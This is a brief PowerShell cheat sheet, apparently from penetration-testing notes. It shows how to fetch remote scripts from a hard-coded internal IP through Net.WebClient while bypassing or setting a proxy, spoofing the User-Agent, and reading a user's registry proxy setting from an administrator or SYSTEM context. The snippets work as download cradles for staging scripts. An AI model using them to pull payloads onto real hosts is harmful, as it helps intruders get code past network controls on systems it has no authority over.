# PowerShell with Proxy and User Agent

## The proxy settings used by Net.WebClient

```powershell
[System.Net.WebRequest]::DefaultWebProxy.GetProxy("http://192.168.0.74/run.ps1")
```

## Set up proxy on the fly

```powershell
$wc = new-object system.net.WebClient
$wc.proxy = $null # Or change the value to proxy IP address
$wc.DownloadString("http://192.168.0.74/run.ps1")
```

## Set up User-Agent on the fly

```powershell
$wc = new-object system.net.WebClient
$wc.Headers.Add('User-Agent', "This is my agent, there is no one like it...")
$wc.DownloadString("http://192.168.0.74/run.ps1")
```

## Get SYSTEM Proxy

Need administrator or equivelent privilege to access registry hive

```powershell
Remove-PSDrive -Name HKU
New-PSDrive -Name HKU -PSProvider Registry -Root HKEY_USERS | Out-Null
$keys = Get-ChildItem 'HKU:\'

# Any SID starting with "S-1-5-21-" is a user account exclusive of the build-in account
ForEach ($key in $keys) {if ($key.Name -like "*S-1-5-21-*") {$start = $key.Name.substring(10);break}}

$proxyAddr=(Get-ItemProperty -Path "HKU:$start\Software\Microsoft\Windows\CurrentVersion\Internet Settings\").ProxyServer
[system.net.webrequest]::DefaultWebProxy = new-object System.Net.WebProxy("http://$proxyAddr")
$wc = new-object system.net.WebClient
$wc.DownloadString("http://192.168.0.74/run2.ps1")
```
